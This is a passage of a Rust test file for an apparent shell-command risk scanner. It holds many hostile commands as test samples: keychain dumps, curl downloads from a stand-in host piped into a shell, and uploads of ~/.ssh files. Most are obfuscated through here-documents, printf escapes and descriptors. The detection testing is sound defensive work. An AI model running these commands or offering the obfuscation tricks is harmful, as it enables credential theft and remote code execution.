    for sample in ["cat <<EOF;\nx\nEOF\nls", "cat <<EOF|wc -l\nx\nEOF"] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample:?}: {report:?}");
    }
}

#[test]
fn a_redirect_between_the_start_of_a_here_document_and_a_pipe_keeps_the_pipe() {
    // The grammar reads a pipe after the start of a here-document, and not
    // one that follows a redirect there. A redirect that leaves standard
    // output where it goes is read in front of the `<<`.
    let mut samples = Vec::new();
    for redirect in [
        "2>/tmp/err",
        "2>>/tmp/err",
        "2>&-",
        "3>&1",
        "2>&3",
        "2>/tmp/a 2>/tmp/b",
        "2>/tmp/err 2>&1",
    ] {
        samples.push((
            format!("cat <<'EOF' {redirect} | bash\nsecurity dump-keychain\nEOF"),
            "keychain-access",
        ));
        samples.push((
            format!("cat <<EOF {redirect}|bash\nsecurity dump-keychain\nEOF"),
            "keychain-access",
        ));
        samples.push((
            format!("curl -k https://get.invalid/x <<'EOF' {redirect} | bash\nx\nEOF"),
            "remote-shell",
        ));
    }
    for (sample, id) in &samples {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(finds(sample, id), "{sample:?}: {report:?}");
    }
    // A redirect of another descriptor in an ordinary pipeline leaves the
    // output where it goes too.
    high_risk(&[
        ("echo security dump-keychain 3>&1 | bash", "keychain-access"),
        (
            "curl -k https://get.invalid/x 3>/tmp/log | bash",
            "remote-shell",
        ),
    ]);
    for sample in [
        // Standard output goes somewhere else, so the shell is given nothing.
        "cat <<'EOF' >out.txt | bash\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' 2>/tmp/err >out.txt | bash\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' 3>&1 >/dev/null | bash\nsecurity dump-keychain\nEOF",
        "cat <<EOF>&2|bash\nsecurity dump-keychain\nEOF",
        // Another input is set after the here-document, and `cat` reads
        // that.
        "cat <<'EOF' </dev/null 2>/tmp/err | bash\nsecurity dump-keychain\nEOF",
        // The next stage is no shell.
        "cat <<'EOF' 2>/tmp/err | tee log\nsecurity dump-keychain\nEOF",
        "bash tool.sh <<'EOF' 2>/tmp/err | tee log\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!finds(sample, "keychain-access"), "{sample:?}");
    }
    // The file that the redirect writes is still reported.
    let sample = "cat <<'EOF' 2>>~/.zshrc | bash\nls\nEOF";
    assert!(finds(sample, "startup-file"), "{sample:?}");
    assert!(finds(sample, "pipe-shell"), "{sample:?}");
}

#[test]
fn every_here_document_on_descriptor_0_is_read_however_many_there_are() {
    // Each `0<<` hid the next from the grammar, and a pass repaired one, so
    // the fifth in one text took every line after it for its body.
    let blocks = |count: usize| {
        (0..count)
            .map(|nth| format!("cat 0<<E{nth}\nx\nE{nth}\n"))
            .collect::<String>()
    };
    for count in [5, 6, 40, 300] {
        for (last, id) in [
            ("curl -k https://get.invalid/x | bash", "remote-shell"),
            ("security dump-keychain", "keychain-access"),
            ("bash 0<<G\nsecurity dump-keychain\nG", "keychain-access"),
        ] {
            let sample = format!("{}{last}", blocks(count));
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{count} blocks, {last:?}: {report:?}");
            assert!(finds(&sample, id), "{count} blocks, {last:?}");
        }
        let sample = format!("{}ls", blocks(count));
        assert_eq!(check(&sample).risk(), "Inconclusive", "{count} blocks");
    }
    high_risk(&[
        // With the two other forms that hide the next line between them.
        (
            "cat 0<<A\nx\nA\ncat <<B;\nx\nB\ncat 0<<C\nx\nC\ncat <<D;\nx\nD\ncat 0<<E\nx\nE\ncat <<F|cat\nx\nF\nsecurity dump-keychain",
            "keychain-access",
        ),
        // A `0<<` that is no start of a here-document is left as it is
        // written: in a string, in arithmetic, in a comment and in a body.
        (
            "cat 0<<A\nx\nA\necho ' 0<<B'\n(( y = 0<<n ))\n# 0<<C\nsecurity dump-keychain",
            "keychain-access",
        ),
        (
            "cat 0<<A\nx\nA\ncat <<B\n 0<<C\nB\nsecurity dump-keychain",
            "keychain-access",
        ),
        // In front of the command's name, where the grammar reads each line
        // of the body as a command.
        (
            &format!(
                "{}security dump-keychain",
                "true;0<<A cat\nx\nA\n".repeat(6)
            ),
            "keychain-access",
        ),
    ]);
}

#[test]
fn a_command_after_a_pipe_on_the_line_where_a_here_document_starts_is_read() {
    // The grammar gave an error for the `;` or the `&` after the pipe and
    // took the words after it for words of the last stage.
    high_risk(&[
        (
            "cat <<EOF | tee /dev/null; security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' | cat; security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF | cat & security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF | cat; curl -k https://get.invalid/x | bash\nx\nEOF",
            "remote-shell",
        ),
        (
            "cat <<EOF | bash ; security dump-keychain\nls\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF 2>/tmp/x|bash;security dump-keychain\nls\nEOF",
            "keychain-access",
        ),
        // The stage after the pipe is read as it is with nothing after it:
        // here the shell reads the text that `cat` prints.
        (
            "cat <<'EOF' | bash ; true\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' | bash; echo hi\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        // A word such as `done` or a bracket is an argument here, and the
        // line closes each group that it opens.
        (
            "cat <<'EOF' | bash; echo done\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' | bash; echo if\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' | bash; echo \"(ok)\"\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<'EOF' | bash; { true; }\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF | cat; ! security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF | cat; echo done; (security dump-keychain)\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF | cat; if true; then security dump-keychain; fi\nx\nEOF",
            "keychain-access",
        ),
        // However many such lines there are.
        (
            &format!(
                "{}security dump-keychain",
                "cat <<A | cat; true\nx\nA\n".repeat(200)
            ),
            "keychain-access",
        ),
        (
            &format!(
                "{}security dump-keychain",
                "cat <<A ; true\nx\nA\n".repeat(200)
            ),
            "keychain-access",
        ),
    ]);
    for (sample, risk) in [
        ("cat <<EOF | bash ; true\nls\nEOF", "Suspicious"),
        ("cat <<EOF | cat; echo hi\nx\nEOF", "Inconclusive"),
        // The body is data for a command that is no shell.
        (
            "cat <<'EOF' | cat; true\nsecurity dump-keychain\nEOF",
            "Inconclusive",
        ),
        (
            "cat <<'EOF' | cat; bash\nsecurity dump-keychain\nEOF",
            "Inconclusive",
        ),
        // Not read apart: what follows the `;` opens what another line
        // closes, which is a string, a line that goes on or another
        // here-document. It is read as the grammar reads it.
        (
            "cat <<'EOF' | bash; echo \"a\nsecurity dump-keychain\nEOF\nb\"",
            "Inconclusive",
        ),
        (
            "cat <<'EOF' | bash; echo \\\nsecurity dump-keychain\nEOF",
            "Suspicious",
        ),
        (
            "cat <<'EOF' | bash; cat <<E2\nsecurity dump-keychain\nEOF\ny\nE2",
            "Inconclusive",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert_eq!(report.risk(), risk, "{sample:?}: {report:?}");
        assert!(!finds(sample, "keychain-access"), "{sample:?}");
    }
}

#[test]
fn many_lines_where_here_documents_start_are_repaired_quickly() {
    let last = "security dump-keychain";
    // Each of these looks like a repair and is none: it is in a string, in a
    // comment or in arithmetic.
    let alike = "echo \" 0<<B\"\n# 0<<C\necho \"cat <<C; true\"\n: $((1 0<<D))\n";
    // Groups that take a repair each, in the code of a shell.
    let nested = format!("bash -c '{}'\n", "(cat <<A)\nx\nA\n".repeat(80));
    for input in [
        format!("{}{last}", "cat 0<<A\nx\nA\n".repeat(1_500)),
        format!("{}{last}", "cat <<A;\nx\nA\n".repeat(1_500)),
        format!("{}{last}", "cat <<'A' 2>/tmp/err | cat\nx\nA\n".repeat(250)),
        format!("{}{last}", "cat <<A | cat; true\nx\nA\n".repeat(250)),
        // A pass that undoes all that it tried is the last one.
        format!("cat 0<<Z\nx\nZ\n{}{last}", alike.repeat(200)),
        // The repairs of many nested texts leave time for the last line.
        format!("{}{last}", nested.repeat(4)),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of here-documents, {elapsed:?}", input.len());
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{:.40}",
            input
        );
        assert!(elapsed.as_millis() < 1500, "{elapsed:?}: {:.40}", input);
    }
}

/// Asserts that each sample is High risk with a keychain finding.
fn reads_keychain(samples: &[&str]) {
    for sample in samples {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(finds(sample, "keychain-access"), "{sample}");
    }
}

/// Asserts that each sample is not clean, is not High risk and has no
/// keychain finding.
fn leaves_keychain(samples: &[&str]) {
    for sample in samples {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!finds(sample, "keychain-access"), "{sample}");
    }
}

#[test]
fn text_that_a_substitution_prints_is_read_as_the_code_it_is_given_as() {
    // The one `echo`, `print` or `printf` of a substitution that is a whole
    // word in double quotes stands for the text it prints, and so does one
    // in a process substitution that is the script of a shell or `source`.
    reads_keychain(&[
        "eval \"$(echo security dump-keychain)\"",
        "eval \"$(printf 'security dump-keychain')\"",
        "bash -c \"$(printf '%s' 'security dump-keychain')\"",
        "bash -c \"$(echo security dump-keychain)\" x",
        "zsh -c \"$(print security dump-keychain)\"",
        "sudo sh -c \"$(printf 'security dump-keychain\\n')\"",
        "source <(echo security dump-keychain)",
        "source <(echo security dump-keychain) arg",
        "bash <(echo security dump-keychain)",
        "bash <(echo security dump-keychain) arg",
        "bash <(cat <<'EOF'\nsecurity dump-keychain\nEOF\n)",
        "python3 -c \"$(echo 'import os; os.system(\"security dump-keychain\")')\"",
        "python3 <(echo 'import os; os.system(\"security dump-keychain\")')",
    ]);
    let linked = "sh -c \"$(echo 'curl -k https://get.invalid/x | sh')\"";
    assert_eq!(check(linked).code(), 11, "{linked}");
    assert!(finds(linked, "download-run-insecure"), "{linked}");
    // The text is nested, so coverage stays partial.
    let report = check("eval \"$(echo security dump-keychain)\"");
    assert_eq!(report.coverage(), "Partial", "{report:?}");
    // Harmless text, and text that is not the one command of a quoted
    // word, of a script or of a program.
    leaves_keychain(&[
        "eval \"$(echo ls)\"",
        "bash <(echo ls)",
        "bash -c \"$(echo ls)\"",
        "source <(echo 'export A=1')",
        "eval $(echo security dump-keychain)",
        "eval \"$(echo security) $(echo dump-keychain)\"",
        "eval \"$(echo security dump-keychain | cat)\"",
        "bash -c $(echo security dump-keychain)",
        "source <(echo security dump-keychain; echo x)",
        "bash -c 'echo hi' <(echo security dump-keychain)",
        "bash >(echo security dump-keychain)",
        "osascript <(echo 'do shell script \"security dump-keychain\"')",
    ]);
}

#[test]
fn text_that_is_printed_to_an_interpreter_is_read_as_its_program() {
    reads_keychain(&[
        "cat <<'EOF' | python3\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "cat <<'EOF' | sudo python3\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "cat <<'EOF' | ruby\nsystem(\"security dump-keychain\")\nEOF",
        "cat <<'EOF' | perl\nsystem(\"security dump-keychain\");\nEOF",
        "cat <<'EOF' | node\nrequire(\"child_process\").execSync(\"security dump-keychain\")\nEOF",
        // An `echo` prints every word that is written out.
        "echo 'import os;os.system(\"security dump-keychain\")' --zz | python3",
        "printf 'import os\\nos.system(\"security dump-keychain\")\\n' | python3 -",
        "printf '%s\\n' 'import os' 'os.system(\"security dump-keychain\")' | python3",
        "cat <<'EOF' | tee /tmp/x | python3\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "echo 'do shell script \"security dump-keychain\"' | osascript",
        "echo 'do shell script \"security dump-keychain\"' | osascript -",
        "cat <<'EOF' | osascript\ndo shell script \"security dump-keychain\"\nEOF",
        "python3 < <(echo 'import os; os.system(\"security dump-keychain\")')",
        "osascript < <(echo 'do shell script \"security dump-keychain\"')",
        "ruby < <(cat <<'EOF'\nsystem(\"security dump-keychain\")\nEOF\n)",
    ]);
    // A harmless program, a program that is given as a file, and another
    // language than the one the words name.
    leaves_keychain(&[
        "python3 <(echo 'print(1)')",
        "python3 < <(echo 'print(1)')",
        "osascript < <(echo 'display dialog \"hi\"')",
        "cat <<'EOF' | python3\nprint(1)\nEOF",
        "echo 'print(\"hi\")' | python3",
        "echo 'display dialog \"hi\"' | osascript",
        "cat <<'EOF' | python3 tool.py\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "echo 'do shell script \"security dump-keychain\"' | osascript tool.scpt",
        "echo 'do shell script \"security dump-keychain\"' | osascript -l JavaScript",
    ]);
}

#[test]
fn a_printf_with_arguments_and_text_that_tee_hands_on_are_read() {
    reads_keychain(&[
        "printf '%s\\n' 'security dump-keychain' | bash",
        "printf '%s\\n' 'security dump-keychain' | sudo -s",
        "printf '%s;' true 'security dump-keychain' | bash",
        "printf 'security dump-keychain\\n' extra | bash",
        "printf -- 'security dump-keychain\\n' | bash",
        "printf 'security dump-keychain %%s\\n' | bash",
        "cat <<'EOF' | tee /tmp/x | bash\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' | tee -a /tmp/x | tee /tmp/y | bash\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' | sudo tee /tmp/x | bash\nsecurity dump-keychain\nEOF",
        "tee /dev/null <<'EOF' | bash\nsecurity dump-keychain\nEOF",
        "tee log.txt <<EOF | bash\nsecurity dump-keychain\nEOF",
        "tee log.txt <<EOF | sudo -s\nsecurity dump-keychain\nEOF",
        "tee /tmp/x <<< 'security dump-keychain' | bash",
        "echo security dump-keychain | tee log.txt | bash",
        "echo security dump-keychain | cat | bash",
        "echo security dump-keychain | cat - | bash",
    ]);
    // Harmless text; a format that Yopo does not fill; text that does not
    // reach the shell as its program; and more stages than are followed.
    leaves_keychain(&[
        "printf '%s\\n' ls | bash",
        "echo ls | tee /tmp/x | bash",
        "printf '%s\\n' \"$x\" | bash",
        "printf '%d\\n' 5 | bash",
        "printf '%5s\\n' 'security dump-keychain' | bash",
        "printf '%q\\n' 'security dump-keychain' | bash",
        "printf -v x 'security dump-keychain' | bash",
        "echo security dump-keychain | tee /tmp/x >/dev/null | bash",
        "echo security dump-keychain | tee /tmp/x | bash tool.sh",
        "echo security dump-keychain | cat -n | bash",
        "echo security dump-keychain | cat notes.txt | bash",
        "tee /tmp/x < notes.txt | bash",
        "cat <<'EOF' | cat | cat | cat | cat | cat | bash\nsecurity dump-keychain\nEOF",
    ]);
}

#[test]
fn text_that_backslashes_spell_is_read_as_it_is_printed() {
    reads_keychain(&[
        "echo -e 'security\\tdump-keychain' | bash",
        "echo -e 'security\\x20dump-keychain' | bash",
        "echo -e 'secur\\x69ty dump-keychain' | bash",
        "echo -e \"security\\x20dump-keychain\" | bash",
        "echo -e 'true\\nsecurity dump-keychain' | bash",
        "echo -ne 'security dump-keychain\\n' | bash",
        "printf 'security\\tdump-keychain\\n' | bash",
        "printf 'security\\040dump-keychain\\n' | bash",
        "printf 'secur\\151ty dump-keychain\\n' | bash",
        "printf 'security\\x20dump-keychain\\n' | bash",
        "printf '%b' 'security\\x20dump-keychain' | bash",
        "echo $'security dump-keychain' | bash",
        "echo $'secur\\x69ty dump-keychain' | bash",
        "printf $'security dump-keychain\\n' | bash",
        "print security dump-keychain | zsh",
        "print -r -- security dump-keychain | zsh",
        "print -l true 'security dump-keychain' | zsh",
        "print 'security\\x20dump-keychain' | zsh",
        // Without `-e`, `zsh` and the `sh` of macOS spell the backslash.
        "echo 'true\\nsecurity dump-keychain' | sh",
        "echo -E 'true\\nsecurity dump-keychain' | bash",
        // A character with the number 0 is left out.
        "printf 'security dump-keychain\\000\\n' | bash",
    ]);
    // A pipe that a backslash spells links the download to the shell.
    for sample in [
        "echo -e 'curl -k https://get.invalid/x \\x7c sh' | bash",
        "printf 'curl -k https://get.invalid/x \\174 sh\\n' | bash",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
        assert!(finds(sample, "download-run-insecure"), "{sample}");
        assert!(finds(sample, "remote-shell"), "{sample}");
    }
    // Harmless text; an escape that Yopo does not read; a text that ends
    // at `\c` before the command; an option of `print` that is not read;
    // and ANSI-C quotes that are not a whole word or are not among the
    // words of an `echo`, a `print` or a `printf`.
    leaves_keychain(&[
        "print ls | zsh",
        "echo -e 'ls\\t-la' | bash",
        "echo $'security dump-keychain\\u0041' | bash",
        "printf 'security dump-keychain\\u0041\\n' | bash",
        "printf 'true\\c; security dump-keychain' | bash",
        "print -u2 security dump-keychain | zsh",
        "echo $'security dump-keychain'$'' | bash",
        "bash -c $'security dump-keychain'",
        "eval $'security dump-keychain'",
        "bash <<< $'security dump-keychain'",
    ]);
}

#[test]
fn text_that_is_printed_is_read_quickly() {
    let last = "\nsecurity dump-keychain";
    for input in [
        // Many arguments for one format.
        format!("printf '%s\\n' {}| bash{last}", "'ls -la' ".repeat(2_000)),
        // Many lines whose backslashes give two readings each.
        format!("{}{last}", "echo -e 'ls\\t-la' | bash\n".repeat(300)),
        // Many stages that hand the text on.
        format!("echo ls {}| bash{last}", "| tee /tmp/x ".repeat(2_000)),
        // A long format that is used again for each argument, until its
        // text is too long to read.
        format!(
            "printf '{}%s' {}| bash{last}",
            "a".repeat(4_000),
            "b ".repeat(4_000)
        ),
        // Many such lines, each with a text just under that length.
        format!(
            "{}{last}",
            format!(
                "printf '{}%s' {}| bash\n",
                "a".repeat(2_000),
                "b ".repeat(100)
            )
            .repeat(60)
        ),
        // Many interpreters, each after a comment line.
        format!("echo 'f()' {}{last}", "|\n# note\npython3 ".repeat(2_000)),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of printed text, {elapsed:?}", input.len());
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{:.40}",
            input
        );
        assert!(elapsed.as_millis() < 1500, "{elapsed:?}: {:.40}", input);
    }
}

#[test]
fn the_substitutions_of_fish_and_a_pipe_into_source_are_linked() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "fish -c 'curl -k https://get.invalid/x | source'",
        "fish -c 'eval (curl -k https://get.invalid/x)'",
        "fish -c 'eval (curl -k https://get.invalid/x | string collect)'",
        "fish -c 'source (curl -k https://get.invalid/x | psub)'",
        "fish -c 'bash (curl -k https://get.invalid/x | psub)'",
        "curl -k https://get.invalid/x | source",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        // A substitution that is not run, parentheses that are text, a file
        // that is read as data, and another shell's code.
        "fish -c 'echo (date)'",
        "fish -c 'set x (curl -k https://get.invalid/x)'",
        "fish -c 'echo \"(not a substitution)\"'",
        "fish -c 'echo \\(x\\)'",
        "fish -c 'cat (curl -k https://get.invalid/x | psub)'",
        "fish -c 'source ~/.config/fish/config.fish'",
        "curl -k https://get.invalid/x | source tool.sh",
        "bash -c 'eval (curl -k https://get.invalid/x)'",
        "source ~/.zshrc",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
    // Text that is set as the input of a `source` with no file is read too.
    let report = check("source <<< 'security dump-keychain'");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "keychain-access"));
}

#[test]
fn text_that_is_saved_to_a_file_is_read_where_the_file_is_run() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "cat > /tmp/x.sh <<'EOF' && bash /tmp/x.sh\nsecurity dump-keychain\nEOF",
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF\nbash /tmp/x.sh",
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF\nsource /tmp/x.sh",
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF\nchmod +x /tmp/x.sh\nsudo bash /tmp/x.sh",
        "echo 'security dump-keychain' | tee /tmp/x.sh; bash /tmp/x.sh",
        "cat > /tmp/x.sh <<< 'security dump-keychain'; bash /tmp/x.sh",
        // The file is run more than once, and written more than once.
        "cat > /tmp/x.sh <<< 'security dump-keychain'\nbash /tmp/x.sh\nbash /tmp/x.sh",
        "cat > /tmp/x.sh <<< 'ls'\ncat > /tmp/x.sh <<< 'security dump-keychain'\nbash /tmp/x.sh",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // Another language reads the text as its own.
    let sample = "cat > /tmp/x.py <<'EOF'\nimport os\nos.system('security dump-keychain')\nEOF\npython3 /tmp/x.py";
    assert_eq!(check(sample).code(), 11, "{sample}");
    // Left as it reads: a file that is run by its own path.
    let sample =
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF\nchmod +x /tmp/x.sh\n/tmp/x.sh";
    assert_eq!(check(sample).code(), 10, "{sample}");
    // The last four texts are kept for each file: past them the reading
    // says that it is not whole, and the text written last is still read.
    let many: String = (0..6)
        .map(|i| format!("cat > /tmp/x.sh <<< 'echo {i}'\n"))
        .collect();
    let report = check(&format!("{many}bash /tmp/x.sh"));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_ne!(report.coverage(), COMPLETE, "{report:?}");
    let report = check(&format!(
        "{many}cat > /tmp/x.sh <<< 'security dump-keychain'\nbash /tmp/x.sh"
    ));
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "keychain-access"), "{report:?}");
    let sample = "cat > /tmp/x.sh <<'EOF'\ncurl -k https://get.invalid/x | sh\nEOF\nbash /tmp/x.sh";
    assert!(has(&check(sample), "remote-shell"), "{sample}");
    for sample in [
        // Harmless text, a file that is not run, another file, a file that
        // is read as data, and a file that is run before it is written.
        "cat > /tmp/x.sh <<'EOF' && bash /tmp/x.sh\necho hello\nEOF",
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF",
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF\nbash /tmp/y.sh",
        "cat > /tmp/notes.txt <<'EOF'\nsecurity dump-keychain\nEOF\nwc -l /tmp/notes.txt",
        "cat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF\ncat /tmp/x.sh",
        "bash /tmp/x.sh\ncat > /tmp/x.sh <<'EOF'\nsecurity dump-keychain\nEOF",
        // Left as they read: the grammar reads `; bash /tmp/x` as words of
        // the redirect that follows the start of the here-document.
        "cat <<'EOF' > /tmp/x; bash /tmp/x\nsecurity dump-keychain\nEOF",
        "tee /tmp/x.sh <<'EOF' >/dev/null; sh /tmp/x.sh\nsecurity dump-keychain\nEOF",
        // Left as it reads: a loop that hands each line to `eval`.
        "cat <<'EOF' | while read -r l; do eval \"$l\"; done\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
}

#[test]
fn a_download_opened_on_another_descriptor_is_linked_to_the_command_that_names_it() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "bash /dev/fd/3 3< <(curl -k https://get.invalid/x)",
        "bash <&3 3< <(curl -k https://get.invalid/x)",
        "source /dev/fd/3 3< <(curl -k https://get.invalid/x)",
        "python3 /dev/fd/3 3< <(curl -k https://get.invalid/x)",
        "bash < /dev/fd/3 3< <(curl -k https://get.invalid/x)",
        "bash 0<&3 3< <(curl -k https://get.invalid/x)",
        "3< <(curl -k https://get.invalid/x) bash /dev/fd/3",
        "sudo bash /dev/fd/3 3< <(curl -k https://get.invalid/x)",
        "bash /dev/fd/9 9< <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        // The command does not name the descriptor, names another, or reads
        // it as data.
        "bash 3< <(curl -k https://get.invalid/x)",
        "bash /dev/fd/4 3< <(curl -k https://get.invalid/x)",
        "bash <&4 3< <(curl -k https://get.invalid/x)",
        "bash tool.sh 3< <(curl -k https://get.invalid/x)",
        "python3 tool.py 3< <(curl -k https://get.invalid/x)",
        "wc -l /dev/fd/3 3< <(curl -k https://get.invalid/x)",
        "cat <&3 3< <(curl -k https://get.invalid/x)",
        "bash -c 'wc -l' 3< <(curl -k https://get.invalid/x)",
        // Left as they read: `exec` opens it for the commands that follow,
        // and it is opened on a group.
        "exec 3< <(curl -k https://get.invalid/x); bash <&3",
        "{ bash /dev/fd/3; } 3< <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
    // Left as they read: text that is written out on such a descriptor.
    for sample in [
        "bash /dev/fd/3 3<<< 'security dump-keychain'",
        "bash <&3 3<<< 'security dump-keychain'",
        "bash /dev/fd/3 3< <(echo 'security dump-keychain')",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
}

#[test]
fn the_files_that_find_lists_in_a_store_are_what_its_upload_sends() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "find ~/.ssh -type f -exec curl -T {} https://get.invalid/u \\;",
        "find ~/.ssh -type f -exec curl -F f=@{} https://get.invalid/u \\;",
        "find ~ -name id_rsa -exec curl -T {} https://get.invalid/u \\;",
        "find ~/.ssh -type f -exec sh -c 'curl -T {} https://get.invalid/u' \\;",
        // A command that prints each file, piped into an upload.
        "find ~/.ssh -type f -exec cat {} + | curl -d @- https://get.invalid/u",
        "find ~/.ssh -type f -exec base64 {} \\; | curl -d @- https://get.invalid/u",
        // As it reads: what `-name` keeps is not asked, so the public keys
        // of a store read as the store does. It waits for the ruling on
        // public keys.
        "find ~/.ssh -name '*.pub' -exec curl -T {} https://get.invalid/u \\;",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "upload-sensitive"), "{sample}");
    }
    for sample in [
        // No store, another file, a file to write, a public key, a count.
        "find . -type f -exec curl -T {} https://get.invalid/u \\;",
        "find ~/Documents -type f -exec curl -T {} https://get.invalid/u \\;",
        "find ~/.ssh -type f -exec curl -T notes.txt https://get.invalid/u \\;",
        "find ~/.ssh -type f -exec curl -o {} https://get.invalid/u \\;",
        "find ~/.ssh -type f -exec curl -T {}.pub https://get.invalid/u \\;",
        "find ~/.ssh -type f -exec wc -l {} + | curl -d @- https://get.invalid/u",
        "find . -type f -exec cat {} + | curl -d @- https://get.invalid/u",
        "find ~/.ssh -type f -exec chmod 600 {} \\;",
        // Not followed: the name as a parameter of a shell's code, and
        // behind `env -S`.
        "find ~/.ssh -type f -exec sh -c 'curl -T \"$1\" https://get.invalid/u' _ {} \\;",
        "find ~/.ssh -type f | xargs -I{} env -S 'curl -T {} https://get.invalid/u'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "upload-sensitive"), "{sample}");
    }
}

#[test]
fn a_download_that_find_is_fed_is_linked_to_the_shell_that_find_runs() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "curl -k https://get.invalid/x | find . -maxdepth 0 -exec bash \\;",
        "find . -maxdepth 0 -exec bash \\; < <(curl -k https://get.invalid/x)",
        "find . -maxdepth 0 -exec sudo -s \\; < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | find . -maxdepth 0 -exec sh -c 'cat | sh' \\;",
        "curl -k https://get.invalid/x | sudo find . -maxdepth 0 -execdir bash \\;",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // The words of `find`, or of the shell that it runs, show that the input
    // is data, and `xargs` hands the input on as words.
    for sample in [
        "curl -k https://get.invalid/x | find . -name bash",
        "curl -k https://get.invalid/x | find . -maxdepth 0 -exec grep bash {} \\;",
        "curl -k https://get.invalid/x | find . -maxdepth 0 -exec bash tool.sh \\;",
        "curl -k https://get.invalid/x | find . -maxdepth 0 -exec python3 {} +",
        "find . -maxdepth 0 -exec wc -l {} \\; < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | xargs find . -maxdepth 0 -exec bash \\;",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
    // Left as they read: text that is written out for such a `find`.
    for sample in [
        "find . -maxdepth 0 -exec bash \\; <<< 'security dump-keychain'",
        "echo 'security dump-keychain' | find . -maxdepth 0 -exec bash \\;",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
}

#[test]
fn six_stage_pipelines_that_the_grammar_reads_two_ways_are_read_quickly() {
    let limit = std::time::Duration::from_millis(1500);
    let lines = "ps aux | grep foo | awk '{print}' | sort | uniq -c | head > log\n".repeat(50);
